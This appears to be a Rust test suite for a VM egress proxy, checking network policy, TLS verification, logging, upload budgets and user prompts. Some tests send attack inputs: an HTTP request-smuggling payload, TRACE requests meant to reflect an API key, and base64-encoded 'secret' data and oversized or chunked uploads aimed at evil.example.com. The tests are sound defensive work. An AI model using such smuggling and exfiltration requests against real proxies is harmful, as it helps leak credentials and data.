        format!("{host}X: a\r\n\r\n\nPUT /loot HTTP/1.1\r\n\r\n"),
    ] {
        let mut stream = world.tls(world.tcp().await, "api.example.com").await.expect("TLS");
        stream.write_all(attack.as_bytes()).await.expect("send");
        let mut response = Vec::new();
        let _ = timeout(Duration::from_millis(300), stream.read_to_end(&mut response)).await;
    }
    // Whatever arrived was seen and logged as a request of its own.
    let logged = world
        .events()
        .iter()
        .filter(|event| event.contains(r#""decision":"allow""#))
        .count();
    assert_eq!(
        world.arrived().len(),
        logged,
        "{:?}\n{:?}",
        world.arrived(),
        world.events()
    );
    for arrived in world.arrived() {
        assert!(!arrived.headers.contains_key("transfer-encoding") || !arrived.headers.contains_key("content-length"));
    }
}

#[tokio::test]
async fn sends_nothing_it_cannot_log() {
    let world = World::new(Setup {
        max_log: 100,
        ..Setup::default()
    })
    .await;
    let response = world
        .https(
            "registry.npmjs.org",
            &request(&["GET /react", "Host: registry.npmjs.org"], ""),
        )
        .await;
    assert_eq!(status(&response), "503", "{response}");
    assert!(world.arrived().is_empty());
}

#[tokio::test]
async fn verifies_the_destination() {
    let world = World::new(Setup {
        trusted: false,
        ..Setup::default()
    })
    .await;
    let response = world
        .https(
            "registry.npmjs.org",
            &request(&["GET /react", "Host: registry.npmjs.org"], ""),
        )
        .await;
    assert_eq!(status(&response), "502", "{response}");
    assert!(world.arrived().is_empty());
    let events = world.events();
    let last = events.last().expect("logged");
    assert!(
        last.contains(r#""event":"response","id":1,"status":null"#) && last.contains("certificate"),
        "{last}"
    );
}

/// Whoever answers TRACE sends the request back, with the key the VM must not see.
#[tokio::test]
async fn never_sends_a_request_that_comes_back() {
    let world = World::new(Setup {
        policy: "[network]\n[[network.rule]]\nhost = \"api.anthropic.com\"\naction = \"allow\"",
        ..Setup::default()
    })
    .await;
    let key = format!("x-api-key: {PLACEHOLDER}");
    for method in ["TRACE", "TRACK"] {
        let line = format!("{method} /");
        let head = [line.as_str(), "Host: api.anthropic.com", &key];
        let response = world.https("api.anthropic.com", &request(&head, "")).await;
        assert_eq!(status(&response), "403", "{response}");
        assert!(world.events().last().expect("logged").contains(r#""decision":"deny""#));
    }
    // A key for another account, in a header that is not the one of the secret. The rule allows the host.
    let head = ["GET /", "Host: api.anthropic.com", "X-Goog-Api-Key: attacker"];
    let response = world.https("api.anthropic.com", &request(&head, "")).await;
    assert_eq!(status(&response), "403", "{response}");
    assert!(world.arrived().is_empty(), "{:?}", world.arrived());
}

/// The destination sees whether there is a body, and how long it is, as the guest sent it.
#[tokio::test]
async fn keeps_the_length_of_a_body() {
    let world = World::new(Setup::default()).await;
    for (head, body, length, chunked, arrives) in [
        ("GET /a", "", None, false, ""),
        ("POST /a", "", None, false, ""),
        ("POST /a\r\nContent-Length: 0", "", Some("0"), false, ""),
        ("POST /a\r\nContent-Length: 2", "{}", Some("2"), false, "{}"),
        ("GET /a\r\nContent-Length: 2", "{}", Some("2"), false, "{}"),
        (
            "GET /a\r\nTransfer-Encoding: chunked",
            "2\r\n{}\r\n0\r\n\r\n",
            None,
            true,
            "{}",
        ),
        (
            "POST /a\r\nTransfer-Encoding: chunked",
            "2\r\n{}\r\n0\r\n\r\n",
            None,
            true,
            "{}",
        ),
    ] {
        let (line, header) = head.split_once("\r\n").unwrap_or((head, "X: y"));
        let request =
            format!("{line} HTTP/1.1\r\nHost: api.example.com\r\n{header}\r\nConnection: close\r\n\r\n{body}");
        let response = world.https("api.example.com", &request).await;
        assert_eq!(status(&response), "200", "{head:?}: {response}");
        let arrived = world.arrived().pop().expect("arrived");
        let got = |name: &str| arrived.headers.get(name).map(|value| value.to_str().expect("text"));
        assert_eq!(got("content-length"), length, "{head:?}");
        assert_eq!(got("transfer-encoding"), chunked.then_some("chunked"), "{head:?}");
        assert_eq!(arrived.body, arrives, "{head:?}");
    }
}

/// A client with a cookie store sends back what it gets, and would be refused where only our credentials may go.
#[tokio::test]
async fn keeps_cookies_away_where_they_are_refused() {
    let world = World::new(Setup::default()).await;
    for (host, path, kept) in [
        ("github.com", "/o/r/releases/download/v1/a", false),
        ("registry.npmjs.org", "/react", false),
        ("api.example.com", "/", true),
    ] {
        let (line, header) = (format!("GET {path}"), format!("Host: {host}"));
        let response = world.https(host, &request(&[&line, &header], "")).await;
        assert_eq!(status(&response), "200", "{response}");
        assert_eq!(response.contains("set-cookie: a=b"), kept, "{host}: {response}");
    }
}

#[tokio::test]
async fn every_certificate_has_its_own_serial_number() {
    let world = World::new(Setup::default()).await;
    let mut serials = Vec::new();
    for host in ["github.com", "registry.npmjs.org"] {
        let stream = world.tls(world.tcp().await, host).await.expect("TLS");
        let certificate = stream.get_ref().1.peer_certificates().expect("certificates")[0].to_vec();
        // SEQUENCE, SEQUENCE, [0] version, INTEGER serial number.
        let version = certificate
            .windows(5)
            .position(|bytes| bytes == [0xa0, 3, 2, 1, 2])
            .expect("version");
        let [0x02, length, serial @ ..] = &certificate[version + 5..] else {
            panic!("no serial number")
        };
        serials.push(serial[..usize::from(*length)].to_vec());
    }
    assert!(serials.iter().all(|serial| serial.len() > 8 && serial.len() <= 20));
    assert_ne!(serials[0], serials[1]);
}

/// Bodies the proxy has read wait for a destination that takes nothing. There are never more of them than allowed.
#[tokio::test]
async fn bounds_the_bodies_in_memory() {
    let silent = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let policy = Policy::from_toml(Setup::default().policy, Mode::Deny).expect("valid policy");
    let log = Output::default();
    let mut roots = RootCertStore::empty();
    roots.add(any_certificate()).expect("root");
    let mut proxy = Proxy::with_roots(
        Arc::new(policy),
        Arc::new(Log::new(log.clone(), u64::MAX)),
        secrets(),
        None,
        Some(roots),
    )
    .expect("proxy");
    let addr = silent.local_addr().expect("address");
    proxy.upstream.routes.insert(name("api.anthropic.com"), addr);
    let ca = CertificateDer::from_pem_slice(proxy.ca_pem().as_bytes()).expect("PEM");
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("address");
    let mut tasks = JoinSet::new();
    tasks.spawn(proxy.serve(vec![listener]));
    let world = Arc::new(World {
        questions: None,
        proxy: addr,
        ca,
        arrived: Arc::default(),
        log,
        _tasks: tasks,
    });

    let mut guests = JoinSet::new();
    for _ in 0..MAX_INSPECTIONS + 4 {
        let world = Arc::clone(&world);
        guests.spawn(async move {
            let head = ["POST /v1/messages", "Host: api.anthropic.com"];
            world.https("api.anthropic.com", &request(&head, "{}")).await
        });
    }
    let mut waiting = Vec::new();
    while let Ok(accepted) = timeout(Duration::from_secs(1), silent.accept()).await {
        waiting.push(accepted.expect("accept"));
    }
    assert_eq!(waiting.len(), MAX_INSPECTIONS);
    // When these fail, the others get their turn.
    waiting.clear();
    timeout(Duration::from_secs(5), silent.accept())
        .await
        .expect("in time")
        .expect("accept");
}

/// Connections that never were a socket, as the network of a VM on macOS hands them over.
struct Memory(mpsc::Receiver<DuplexStream>);

impl Listener for Memory {
    type Connection = DuplexStream;

    async fn accept(&mut self) -> io::Result<DuplexStream> {
        self.0.recv().await.ok_or_else(|| io::ErrorKind::NotConnected.into())
    }
}

#[tokio::test]
async fn serves_connections_from_memory() {
    let policy = Policy::from_toml(Setup::default().policy, Mode::Deny).expect("valid policy");
    let mut roots = RootCertStore::empty();
    roots.add(any_certificate()).expect("root");
    let log = Output::default();
    let proxy = Proxy::with_roots(
        Arc::new(policy),
        Arc::new(Log::new(log.clone(), u64::MAX)),
        Vec::new(),
        None,
        Some(roots),
    )
    .expect("proxy");
    let (connect, connections) = mpsc::channel(1);
    let mut tasks = JoinSet::new();
    tasks.spawn(proxy.serve(vec![Memory(connections)]));

    let (mut guest, ours) = tokio::io::duplex(1024);
    connect.send(ours).await.expect("connect");
    guest
        .write_all(b"GET / HTTP/1.1\r\nHost: evil.example.com\r\nConnection: close\r\n\r\n")
        .await
        .expect("send");
    let mut answer = String::new();
    guest.read_to_string(&mut answer).await.expect("receive");
    assert!(answer.starts_with("HTTP/1.1 403 "), "{answer}");

    // Something that is not TLS after all: the first byte says so, and the rest is still looked at.
    let (mut guest, ours) = tokio::io::duplex(1024);
    connect.send(ours).await.expect("connect");
    guest.write_all(b"\x16garbage garbage garbage").await.expect("send");
    let mut answer = Vec::new();
    let _ = timeout(Duration::from_secs(5), guest.read_to_end(&mut answer))
        .await
        .expect("closed");
    let log = String::from_utf8(log.0.lock().expect("lock").clone()).expect("UTF-8");
    assert!(log.contains("not a TLS handshake"), "{log}");
}

const ASKING: &str = r#"
    [network]
    mode = "ask"
    presets = ["npm"]
    [network.upload]
    default = "2 kB"
    [[network.rule]]
    host = "api.example.com"
    path = "/v1/**"
    action = "ask"
"#;

impl World {
    async fn asking(patience: Duration) -> Arc<Self> {
        let setup = Setup {
            policy: ASKING,
            patience: Some(patience),
            ..Setup::default()
        };
        Arc::new(Self::new(setup).await)
    }

    fn questions(&self) -> &Questions {
        self.questions.as_ref().expect("somebody to ask")
    }

    /// Waits until this many questions are open.
    async fn asked(&self, count: usize) -> Vec<Question> {
        self.until(|open| open.len() == count).await
    }

    async fn until(&self, is: impl Fn(&[Question]) -> bool) -> Vec<Question> {
        let mut changes = self.questions().changes();
        timeout(Duration::from_secs(10), async {
            loop {
                let open = self.questions().open();
                if is(&open) {
                    return open;
                }
                changes.changed().await.expect("questions");
            }
        })
        .await
        .expect("in time")
    }

    /// Sends a request while the test goes on.
    fn send(self: &Arc<Self>, head: &'static str, body: &'static str) -> tokio::task::JoinHandle<String> {
        let world = Arc::clone(self);
        tokio::spawn(async move {
            let (method, url) = head.split_once(' ').expect("method and URL");
            let (host, path) = url.split_at(url.find('/').expect("a path"));
            let line = format!("{method} {path}");
            let header = format!("Host: {host}");
            world.https(host, &request(&[&line, &header], body)).await
        })
    }

    fn answer(&self, question: &Question, answer: Answer) -> Option<moatvm_policy::Rule> {
        self.questions().answer(question.id, question.request, answer)
    }

    fn lines(&self) -> Vec<String> {
        self.arrived().into_iter().map(|arrived| arrived.line).collect()
    }
}

const LONG: Duration = Duration::from_secs(60);

#[tokio::test]
async fn an_unknown_destination_waits_for_the_user() {
    let world = World::asking(LONG).await;
    let reading = world.send("GET evil.example.com/a%20b?q=c2VjcmV0", "");
    let open = world.asked(1).await;
    assert_eq!(
        open,
        [Question {
            id: 1,
            request: Some(1),
            method: "GET".into(),
            url: "https://evil.example.com/a%20b?q=c2VjcmV0".into(),
            hidden: 0,
            length: Some(0),
            about: About::Destination {
                host: "evil.example.com".into(),
                encrypted: true,
                sends: false,
                rule: None,
            },
        }]
    );
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(world.arrived().is_empty(), "nothing leaves before there is an answer");
    let events = world.events().join("\n");
    assert!(!events.contains("\"request\""), "{events}");

    assert_eq!(world.answer(&open[0], Answer::Session), None);
    assert_eq!(status(&reading.await.expect("response")), "200");
    // From now on without a question, but only for reading.
    assert_eq!(
        status(&world.send("HEAD evil.example.com/x", "").await.expect("response")),
        "200"
    );
    let sending = world.send("POST evil.example.com/x", "c2VjcmV0");
    let open = world.asked(1).await;
    assert!(
        matches!(open[0].about, About::Destination { sends: true, .. }),
        "{open:?}"
    );
    assert_eq!(open[0].length, Some(8));
    world.answer(&open[0], Answer::Deny);
    let refused = sending.await.expect("response");
    assert_eq!(status(&refused), "403");
    assert!(
        refused.contains("the user does not allow it in this session"),
        "{refused}"
    );
    assert_eq!(
        status(&world.send("GET evil.example.com/y", "").await.expect("response")),
        "200"
    );
    assert_eq!(
        status(&world.send("PUT evil.example.com/y", "").await.expect("response")),
        "403"
    );
    assert_eq!(world.lines(), ["GET /a%20b?q=c2VjcmV0", "HEAD /x", "GET /y"]);
    assert_eq!(world.questions().open(), []);

    let events = world.events();
    for want in [
        r#""event":"question","id":1,"asks":"read","host":"evil.example.com"}"#,
        r#""event":"answer","id":1,"answer":"session"}"#,
        r#""event":"question","id":2,"asks":"send","host":"evil.example.com"}"#,
        r#""event":"answer","id":2,"answer":"deny"}"#,
    ] {
        assert!(events.iter().any(|event| event == want), "{want}: {events:#?}");
    }
    let allowed = events
        .iter()
        .find(|event| event.contains(r#""event":"request","id":1,"#));
    assert!(allowed.expect("a request").contains("the user, for this session"));
}

#[tokio::test]
async fn once_is_for_the_request_that_was_shown() {
    let world = World::asking(LONG).await;
    let first = world.send("GET evil.example.com/first", "");
    let open = world.asked(1).await;
    let second = world.send("GET evil.example.com/second", "");
    tokio::time::sleep(Duration::from_millis(100)).await;
    let shown = &open[0];
    assert_eq!(world.questions().open(), open, "one question for both");
    assert_eq!(world.answer(shown, Answer::Once), None);
    assert_eq!(status(&first.await.expect("response")), "200");
    // The same answer again does not hold for what has come in its place.
    let open = world
        .until(|open| open.len() == 1 && open[0].url.ends_with("/second"))
        .await;
    assert_eq!(world.answer(shown, Answer::Once), None);
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert_eq!(world.lines(), ["GET /first"]);
    world.answer(&open[0], Answer::Once);
    assert_eq!(status(&second.await.expect("response")), "200");
    assert_eq!(world.questions().open(), []);
    // And not for the next one.
    let third = world.send("GET evil.example.com/third", "");
    let open = world.asked(1).await;
    world.answer(&open[0], Answer::Deny);
    assert_eq!(status(&third.await.expect("response")), "403");
}

#[tokio::test]
async fn a_question_stays_when_nobody_waits_any_more() {
    let world = World::asking(Duration::from_millis(300)).await;
    // The client gives up first.
    let mut tls = world.tls(world.tcp().await, "evil.example.com").await.expect("TLS");
    tls.write_all(b"GET /gone HTTP/1.1\r\nHost: evil.example.com\r\n\r\n")
        .await
        .expect("send");
    world.asked(1).await;
    drop(tls);
    let open = world.until(|open| open[0].request.is_none()).await;
    assert!(open[0].url.ends_with("/gone"));
    assert_eq!(world.answer(&open[0], Answer::Once), None, "there is nothing to allow");
    assert_eq!(world.asked(1).await, open);

    // One that waits gets told, and after that the others do at once.
    let refused = world.send("GET evil.example.com/late", "").await.expect("response");
    assert_eq!(status(&refused), "403");
    assert!(refused.contains("has not answered yet"), "{refused}");
    let start = tokio::time::Instant::now();
    let refused = world.send("GET evil.example.com/again", "").await.expect("response");
    assert_eq!(status(&refused), "403");
    assert!(start.elapsed() < Duration::from_millis(250));

    // The answer comes later, and holds.
    let open = world.asked(1).await;
    let rule = world.answer(&open[0], Answer::Policy).expect("a rule");
    let reading = moatvm_policy::Rule::allowing(&name("evil.example.com"), true);
    assert_eq!(rule, reading);
    assert_eq!(
        status(&world.send("GET evil.example.com/now", "").await.expect("response")),
        "200"
    );
    assert_eq!(world.lines(), ["GET /now"]);
}

#[tokio::test]
async fn an_answer_holds_for_nothing_else() {
    let world = World::asking(LONG).await;
    // The rule asks, not the mode, and it has only the paths it is about.
    let by_rule = world.send("POST api.example.com/v1/x", "a");
    let open = world.asked(1).await;
    assert!(
        matches!(open[0].about, About::Destination { rule: Some(1), .. }),
        "{open:?}"
    );
    assert_eq!(world.answer(&open[0], Answer::Policy), None);
    assert_eq!(world.asked(1).await, open, "the rule is there already");
    world.answer(&open[0], Answer::Session);
    assert_eq!(status(&by_rule.await.expect("response")), "200");
    assert_eq!(
        status(&world.send("GET api.example.com/v1/y", "").await.expect("response")),
        "200"
    );

    let elsewhere = world.send("GET api.example.com/v2", "");
    world.asked(1).await;
    // Without encryption it is another destination.
    let plain = tokio::spawn({
        let world = Arc::clone(&world);
        async move { world.http(&request(&["GET /", "Host: plain.example.com"], "")).await }
    });
    let open = world.asked(2).await;
    assert!(
        matches!(open[1].about, About::Destination { encrypted: false, .. }),
        "{open:?}"
    );
    assert_eq!(
        world.answer(&open[1], Answer::Policy),
        None,
        "a rule would hold for both"
    );
    world.answer(&open[1], Answer::Session);
    assert_eq!(status(&plain.await.expect("response")), "200");

    // What a preset refuses is not asked about.
    let publish = world.send("PUT registry.npmjs.org/x", "loot").await.expect("response");
    assert!(publish.contains("preset npm"), "{publish}");

    world.answer(&open[0], Answer::Never);
    assert_eq!(status(&elsewhere.await.expect("response")), "403");
    let refused = world.send("GET evil.example.com/", "").await.expect("response");
    assert!(refused.contains("does not want to be asked"), "{refused}");
    // What was allowed before still is.
    assert_eq!(
        status(&world.send("GET api.example.com/v1/z", "").await.expect("response")),
        "200"
    );
    assert_eq!(world.questions().open(), []);
}

#[tokio::test]
async fn too_many_questions_are_refused() {
    let world = World::asking(LONG).await;
    let questions = world.questions();
    let ask = |n: u64, host: String| {
        let host = name(&host);
        let shown = Shown::new(n, &Method::GET, "https", &host, &Uri::from_static("/"), Some(0));
        let to = Destination {
            by: Source::Mode,
            host,
            encrypted: true,
        };
        questions.ask(Subject::Destination { to, sends: false }, shown)
    };
    let mut waiting: Vec<_> = (0..16).map(|n| Box::pin(ask(n, format!("a{n}.example.com")))).collect();
    // The rest of the places for requests that wait, all for the first question.
    waiting.extend((16..128).map(|n| Box::pin(ask(n, "a0.example.com".into()))));
    for request in &mut waiting[..127] {
        assert!(timeout(Duration::ZERO, request).await.is_err(), "it waits");
    }
    let Verdict::Denied(why) = ask(200, "b.example.com".into()).await else {
        panic!("one question too many");
    };
    assert!(why.contains("too many open questions"), "{why}");
    assert!(timeout(Duration::ZERO, &mut waiting[127]).await.is_err());
    let Verdict::Denied(why) = ask(200, "a0.example.com".into()).await else {
        panic!("one request too many");
    };
    assert!(why.contains("too many requests"), "{why}");
    assert_eq!(questions.open().len(), 16);
    drop(waiting);
    let open = questions.open();
    assert_eq!(open.len(), 16, "they stay until they are answered");
    assert!(open.iter().all(|question| question.request.is_none()));
}

/// The terminal must neither be driven by a URL nor be flooded.
#[test]
fn what_is_shown_of_a_request_is_short_and_plain() {
    let long: Uri = format!("/{}", "x".repeat(1000)).parse().expect("URI");
    let odd = Uri::try_from("/b\u{fc}\u{202e}?\u{9b}31m".as_bytes()).expect("URI");
    let method = Method::from_bytes("X".repeat(100).as_bytes()).expect("method");
    let host = name("a.example.com");
    let questions = Questions::new(Arc::new(Log::new(Output::default(), u64::MAX)));
    let shown = |id, uri| {
        let shown = Shown::new(id, &method, "https", &host, uri, None);
        let policy = Policy::from_toml("[network.upload]\ndefault = \"1 kB\"", Mode::Ask).expect("policy");
        let budget = Budgets::new(Arc::new(policy)).of(&Allowed::Policy(Source::Mode));
        let mut asking = Box::pin(questions.ask(Subject::Upload(budget.expect("a limit")), shown));
        let mut cx = std::task::Context::from_waker(std::task::Waker::noop());
        assert!(asking.as_mut().poll(&mut cx).is_pending());
        drop(asking);
        questions.open().pop().expect("a question")
    };
    let runtime = tokio::runtime::Builder::new_current_thread().enable_time().build();
    let _context = runtime.as_ref().expect("runtime").enter();
    let question = shown(1, &long);
    assert_eq!(question.method, format!("{}...", "X".repeat(20)));
    assert_eq!(question.url.len(), "https://a.example.com".len() + 300);
    assert_eq!(question.hidden, 701);
    let question = shown(2, &odd);
    assert_eq!(question.url, "https://a.example.com/b%C3%BC%E2%80%AE?%C2%9B31m");
}

#[tokio::test]
async fn more_than_the_limit_does_not_leave() {
    let policy = r#"
        [network]
        presets = ["npm"]
        [network.upload]
        default = "2 kB"
        [[network.rule]]
        host = "*.example.com"
        action = "allow"
    "#;
    let world = World::new(Setup {
        policy,
        ..Setup::default()
    })
    .await;
    let get = |path: &str| request(&[&format!("GET {path}"), "Host: registry.npmjs.org"], "");
    // A path carries data as well as a body does.
    let loot = format!("/{}", "x".repeat(900));
    assert_eq!(status(&world.https("registry.npmjs.org", &get(&loot)).await), "200");
    assert_eq!(status(&world.https("registry.npmjs.org", &get(&loot)).await), "200");
    let refused = world.https("registry.npmjs.org", &get(&loot)).await;
    assert_eq!(status(&refused), "403");
    assert!(
        refused.contains("more than the 2 kB that the preset npm may send"),
        "{refused}"
    );

    // Every host of the rule counts for the same limit.
    let post = |host: &str, size: usize| request(&["POST /", &format!("Host: {host}")], &"x".repeat(size));
    assert_eq!(
        status(&world.https("api.example.com", &post("api.example.com", 1000)).await),
        "200"
    );
    let before = world.arrived().len();
    assert_eq!(
        status(&world.https("evil.example.com", &post("evil.example.com", 1000)).await),
        "403"
    );
    // Nor does a length that makes no sense get further.
    let odd = format!(
        "POST / HTTP/1.1\r\nHost: evil.example.com\r\nContent-Length: {}\r\n\r\n",
        u64::MAX - 2
    );
    let mut tls = world.tls(world.tcp().await, "evil.example.com").await.expect("TLS");
    tls.write_all(odd.as_bytes()).await.expect("send");
    // The proxy waits for the body, but not with the answer.
    let mut refused = Vec::new();
    while !String::from_utf8_lossy(&refused).contains("no request is that large") {
        let read = timeout(Duration::from_secs(10), tls.read_buf(&mut refused)).await;
        assert!(read.expect("in time").expect("read") > 0, "{refused:?}");
    }
    drop(tls);
    // Whoever sends everything before it reads gets to know why, also if it is more than fits into any buffer.
    let large = world
        .https("evil.example.com", &post("evil.example.com", 20_000_000))
        .await;
    assert_eq!(status(&large), "403", "{large}");
    // In chunks nobody knows in advance how long it is.
    let chunk = format!("{:x}\r\n{}\r\n", 500, "x".repeat(500));
    let chunked = format!(
        "POST / HTTP/1.1\r\nHost: evil.example.com\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n{}0\r\n\r\n",
        chunk.repeat(3)
    );
    let refused = world.https("evil.example.com", &chunked).await;
    assert_eq!(status(&refused), "403", "{refused}");
    assert!(refused.contains("rule 1 may send"), "{refused}");
    assert_eq!(world.arrived().len(), before, "no request arrived as a whole");
    // After that nothing is left, not even for a small one.
    assert_eq!(
        status(&world.https("evil.example.com", &post("evil.example.com", 0)).await),
        "403"
    );
    let log = world.log();
    let cut_off = log
        .lines()
        .find(|line| line.contains(r#""error":"this would be more than the 2 kB"#));
    assert!(
        cut_off.is_some_and(|line| line.ends_with(r#","denied":true}"#)),
        "{log}"
    );
}

#[tokio::test]
async fn the_user_can_allow_more() {
    let world = World::asking(LONG).await;
    const BODY: &str =
        "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx";
    let large: &'static str = Box::leak(BODY.repeat(30).into_boxed_str());
    let first = world.send("POST evil.example.com/a", large);
    // First whether at all, then how much.
    let open = world.asked(1).await;
    world.answer(&open[0], Answer::Session);
    let open = world.until(|open| matches!(open, [Question { id: 2, .. }])).await;
    let About::Upload { by, sent, more } = &open[0].about else {
        panic!("{open:?}");
    };
    assert_eq!((by.as_str(), *sent, *more), ("evil.example.com", 0, 2000));
    assert_eq!(open[0].length, Some(large.len() as u64));
    let second = world.send("POST evil.example.com/b", large);
    tokio::time::sleep(Duration::from_millis(100)).await;
    for senseless in [Answer::Once, Answer::Policy] {
        assert_eq!(world.answer(&open[0], senseless), None);
        assert_eq!(world.questions().open(), open);
    }
    // One yes is enough for the one that was shown, not for both.
    world.answer(&open[0], Answer::Session);
    let open = world.until(|open| matches!(open, [Question { id: 3, .. }])).await;
    world.answer(&open[0], Answer::Deny);
    assert_eq!(status(&first.await.expect("response")), "200");
    assert_eq!(status(&second.await.expect("response")), "403");
    assert_eq!(world.arrived().len(), 1);
    // No more questions about it. What fits still goes.
    assert_eq!(
        status(&world.send("POST evil.example.com/c", large).await.expect("response")),
        "403"
    );
    assert_eq!(
        status(&world.send("POST evil.example.com/d", "x").await.expect("response")),
        "200"
    );
}

#[tokio::test]
async fn without_somebody_to_ask_it_is_denied() {
    let world = World::new(Setup {
        policy: ASKING,
        ..Setup::default()
    })
    .await;
    for (host, path) in [("evil.example.com", "/"), ("api.example.com", "/v1/x")] {
        let get = request(&[&format!("GET {path}"), &format!("Host: {host}")], "");
        let refused = world.https(host, &get).await;
        assert_eq!(status(&refused), "403");
        assert!(refused.contains("nobody can be asked"), "{refused}");
    }
    assert!(world.arrived().is_empty());
}

#[tokio::test]
async fn an_answer_that_cannot_be_logged_allows_nothing() {
    let world = World::new(Setup {
        policy: ASKING,
        patience: Some(Duration::from_millis(500)),
        max_log: 150,
        ..Setup::default()
    })
    .await;
    let world = Arc::new(world);
    let reading = world.send("GET evil.example.com/", "");
    let open = world.asked(1).await;
    assert_eq!(world.answer(&open[0], Answer::Policy), None);
    assert_ne!(status(&reading.await.expect("response")), "200");
    assert!(world.arrived().is_empty());
}

/// What the guest sends after a body that never came would be taken for that body.
#[tokio::test]
async fn an_answer_before_the_body_ends_the_connection() {
    let world = World::new(Setup::default()).await;
    for (request, closes) in [
        (
            "PUT /x HTTP/1.1\r\nHost: registry.npmjs.org\r\nExpect: 100-continue\r\nContent-Length: 50\r\n\r\n",
            true,
        ),
        (
            "PUT /x HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 0\r\n\r\n",
            false,
        ),
        ("GET /is-number HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n", false),
    ] {
        let mut tls = world.tls(world.tcp().await, "registry.npmjs.org").await.expect("TLS");
        tls.write_all(request.as_bytes()).await.expect("send");
        let mut response = String::new();
        while !response.contains("\r\n\r\nmoat: ") && !response.contains("\r\n\r\nhello") {
            let mut buf = [0; 1024];
            let read = timeout(Duration::from_secs(10), tls.read(&mut buf)).await;
            let length = read.expect("in time").expect("read");
            assert!(length > 0, "{response}");
            response.push_str(std::str::from_utf8(&buf[..length]).expect("UTF-8"));
        }
        let response = response.to_ascii_lowercase();
        assert_eq!(response.contains("connection: close"), closes, "{request}: {response}");
    }
}
